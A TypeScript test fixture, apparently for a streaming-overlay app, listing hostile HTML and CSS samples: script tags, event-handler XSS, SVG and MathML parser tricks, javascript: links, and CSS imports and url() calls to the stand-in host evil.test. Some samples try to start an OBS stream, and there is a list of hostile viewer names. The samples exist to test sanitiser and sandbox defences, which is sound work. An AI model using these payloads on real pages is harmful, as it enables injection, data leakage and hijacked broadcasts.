/**
 * Looks that try to do harm (decision 72), for the tests of each layer on its own: the checker refuses every one
 * (check.unit.test.ts), and with the checker switched off neither the frame's script nor the frame's policy lets one do
 * anything (apps/desktop/src/renderer/overlays/widget-look-frame.int.test.ts).
 *
 * RUN is what a script of theirs would do: say it ran, and use the controls OBS puts in every frame.
 */
const RUN = "window.__ran=1;try{obsstudio.startStreaming()}catch(e){};try{top.__ran=1}catch(e){}";
const AWAY = "http://evil.test";

export interface HostileLook {
  readonly name: string;
  readonly html?: string;
  readonly css?: string;
}

export const HOSTILE_LOOKS: readonly HostileLook[] = [
  // Scripts
  { name: "a script", html: `<script>${RUN}</script>` },
  { name: "a script in odd letters and spaces", html: `<ScRiPt\n type="text/javascript" >${RUN}</sCrIpT >` },
  { name: "a script from elsewhere", html: `<script src="${AWAY}/x.js"></script>` },
  { name: "ShowSteward's own script asked for again", html: `<script src="/overlay/player.js" type="module"></script>` },
  { name: "a script in a comment that ends early", html: `<!--><script>${RUN}</script>-->` },
  { name: "a script after a comment ended with --!>", html: `<!-- a --!><script>${RUN}</script>` },
  { name: "a script in a drawing", html: `<svg><script>${RUN}</script></svg>` },
  {
    name: "a script out of an attribute",
    html: `<p title="</p><script>${RUN}</script>">a</p><p title='"><script>${RUN}</script>'>b</p><script>${RUN}</script>`,
  },
  { name: "the end of the frame's own data block", html: `</script><script>${RUN}</script>` },
  { name: "the frame's own words for a data block", html: `<script type="application/json" id="look">{}</script>` },
  // Handlers
  { name: "a picture's error handler", html: `<img src="x" onerror="${RUN}">` },
  { name: "a handler with no spaces before it", html: `<img/src="x"/onerror="${RUN}">` },
  { name: "a drawing's load handler", html: `<svg onload="${RUN}"></svg>` },
  { name: "a handler run by an animation", html: `<p style="animation:a 1ms" onanimationstart="${RUN}">a</p>`, css: "@keyframes a { to { opacity: 1 } }" },
  { name: "a details handler", html: `<details open ontoggle="${RUN}">a</details>` },
  { name: "a movement inside a drawing", html: `<svg><animate onbegin="${RUN}" attributeName="x" dur="1s"></animate></svg>` },
  { name: "a drawing that changes an address", html: `<svg><a><set attributeName="href" to="javascript:${RUN}"></set><text>a</text></a></svg>` },
  { name: "MathML with a hidden style", html: `<math><mtext><table><mglyph><style><!--</style><img src="x" onerror="${RUN}"></table></mtext></math>` },
  { name: "HTML inside a drawing", html: `<svg><foreignObject><img src="x" onerror="${RUN}"></foreignObject></svg>` },
  {
    name: "a drawing used from elsewhere",
    html: `<svg><use href="data:image/svg+xml,<svg id='x' xmlns='http://www.w3.org/2000/svg'><script>${RUN}</script></svg>#x"></use></svg>`,
  },
  {
    name: "a movement that changes an address by another name",
    html: `<svg><a><animate attributeName="xlink:href" values="javascript:${RUN};#a" dur="1s"/><text>a</text></a></svg>`,
  },
  { name: "a drawing that puts a handler in", html: `<svg><rect width="9" height="9"><set attributeName="onclick" to="${RUN}"/></rect></svg>` },
  { name: "a drawing used from elsewhere, by the old name", html: `<svg xmlns:xlink="http://www.w3.org/1999/xlink"><use xlink:href="${AWAY}/x.svg#a"/></svg>` },
  {
    name: "a frame inside HTML inside a drawing",
    html: `<svg><foreignObject width="9" height="9"><iframe srcdoc="<script>${RUN}</script>"></iframe></foreignObject></svg>`,
  },
  {
    name: "HTML named as a sum's own notes",
    html: `<math><semantics><mi>a</mi><annotation-xml encoding="text/html"><img src="x" onerror="${RUN}"></annotation-xml></semantics></math>`,
  },
  {
    name: "a sum that ends inside a form",
    html: `<form><math><mtext></form><form><mglyph><style></math><img src="x" onerror="${RUN}"></style></mglyph></form></mtext></math>`,
  },
  { name: "a page of its own in a template", html: `<div><template shadowrootmode="open"><img src="x" onerror="${RUN}"></template></div>` },
  { name: "words that aren't read when scripts are on", html: `<noscript><p title="</noscript><img src=x onerror=${RUN}>"></noscript>` },
  // Frames and plug-ins
  { name: "a frame", html: `<iframe src="${AWAY}/"></iframe>` },
  { name: "a frame with its page inside", html: `<iframe srcdoc="<script>${RUN}</script>"></iframe>` },
  { name: "a frame holding the overlay page", html: `<iframe src="/overlay/"></iframe>` },
  { name: "a plug-in", html: `<object data="${AWAY}/x.swf"></object><embed src="${AWAY}/x.swf">` },
  // Going somewhere
  { name: "a redirect", html: `<meta http-equiv="refresh" content="0;url=${AWAY}/">` },
  { name: "a redirect to a script", html: `<meta http-equiv="refresh" content="0;url=data:text/html,<script>${RUN}</script>">` },
  { name: "another base address", html: `<base href="${AWAY}/"><img src="lava.png">` },
  { name: "a link to a script", html: `<a href="javascript:${RUN}">a</a>` },
  { name: "a link hidden by a tab", html: `<a href="java&#9;script:${RUN}">a</a>` },
  { name: "a form", html: `<form action="${AWAY}/"><input name="a" autofocus onfocus="${RUN}"><button>a</button></form>` },
  { name: "a page asked for ahead", html: `<link rel="prefetch" href="${AWAY}/"><link rel="dns-prefetch" href="${AWAY}">` },
  { name: "styles from elsewhere", html: `<link rel="stylesheet" href="${AWAY}/x.css">` },
  // Pictures and other files from elsewhere
  { name: "a picture from elsewhere", html: `<img src="${AWAY}/x.png">` },
  { name: "a picture with no scheme", html: `<img src="//evil.test/x.png">` },
  { name: "a picture with a hidden tab and slashes the other way", html: `<img src="ht&#9;tp:\\\\evil.test\\x.png">` },
  { name: "a picture in letters by number", html: `<img src="&#104;ttp&#58;//evil.test/x.png">` },
  { name: "a picture from a list of sizes", html: `<img srcset="${AWAY}/x.png 1x">` },
  { name: "a picture from the media library, not the look's own", html: `<img src="/assets/nunito.ttf">` },
  { name: "a picture out of the look's folder", html: `<img src="../../../overlay/index.html">` },
  { name: "a picture out of its folder, in letters by number", html: `<img src="%2e%2e/%2e%2e/x.png">` },
  { name: "a film and a sound", html: `<video src="${AWAY}/x.webm" autoplay></video><audio src="${AWAY}/x.ogg" autoplay></audio>` },
  { name: "a table's background", html: `<table background="${AWAY}/x.png"><tr><td>a</td></tr></table>` },
  { name: "a drawing's picture", html: `<svg><image href="${AWAY}/x.png"></image></svg>` },
  { name: "a drawing's colour by address", html: `<svg><rect width="9" height="9" fill="url(${AWAY}/x.svg#a)"></rect></svg>` },
  { name: "a drawing's colour by address, spelt with escapes", html: `<svg><rect width="9" height="9" fill="u\\72l(${AWAY}/x.svg#a)"></rect></svg>` },
  { name: "a filter's picture", html: `<svg><filter id="f"><feImage href="${AWAY}/x.png"/></filter><rect width="9" height="9" filter="url(#f)"/></svg>` },
  { name: "an address in a style on one element", html: `<p style="background:url(${AWAY}/x.png)">a</p>` },
  // CSS
  { name: "CSS from elsewhere", css: `@import "${AWAY}/x.css";` },
  { name: "CSS from elsewhere, spelt with escapes", css: `@\\69mport url(${AWAY}/x.css);` },
  { name: "a background from elsewhere", css: `body { background: url("${AWAY}/x.png") }` },
  { name: "url spelt with escapes", css: `body { background: u\\72l("${AWAY}/x.png") }` },
  { name: "url split by a comment and an escaped scheme", css: `body { background: url(ht\\74 p://evil.test/x.png) }` },
  { name: "a background with no scheme", css: "body { background: url(//evil.test/x.png) }" },
  { name: "a picture set", css: `body { background: image-set("${AWAY}/x.png" 1x) }` },
  {
    name: "a value of its own that starts as an address",
    css: `@property --a { syntax: "<url>"; inherits: true; initial-value: url(${AWAY}/x.png) } body { background: var(--a) }`,
  },
  { name: "a font from elsewhere", css: `@font-face { font-family: a; src: url(${AWAY}/x.woff2) } body { font-family: a }` },
  { name: "a pointer from elsewhere", css: `body { cursor: url(${AWAY}/x.cur), auto }` },
  { name: "a whole picture in the CSS", css: "body { background: url(data:image/svg+xml,%3Csvg%20xmlns='http://www.w3.org/2000/svg'/%3E) }" },
  { name: "names read letter by letter", css: `p[title^="a"] { background: url(${AWAY}/a) }` },
  { name: "the end of the style block", css: `</style><script>${RUN}</script><style>` },
  { name: "the end of the style block inside a string", css: `p::before { content: "</style><img src=x onerror=${RUN}>"; background: url(${AWAY}/y) }` },
  { name: "old ways to run a script", css: `p { width: expression(${"alert(1)"}); behavior: url(x.htc); -moz-binding: url(${AWAY}/x.xml#a) }` },
  // Size
  { name: "too much of it", html: "<p>a</p>".repeat(9000) },
  { name: "too deep", html: `${"<div>".repeat(200)}a${"</div>".repeat(200)}` },
];

/** What a viewer may be called, in up to the 100 letters the page takes: every one must be seen as these very letters. */
export const HOSTILE_NAMES: readonly string[] = [
  "<script>window.__ran=1;obsstudio.startStreaming()</script>",
  '<img src=x onerror="window.__ran=1;obsstudio.startStreaming()">',
  "</div></body><style>*{display:none}</style>",
  "{amount} {name} {{label}}",
  "';}body{background:url(http://evil.test/x.png)}/*",
  "&lt;b&gt;&amp;amp; \u202Egnp.exe \u0000",
];
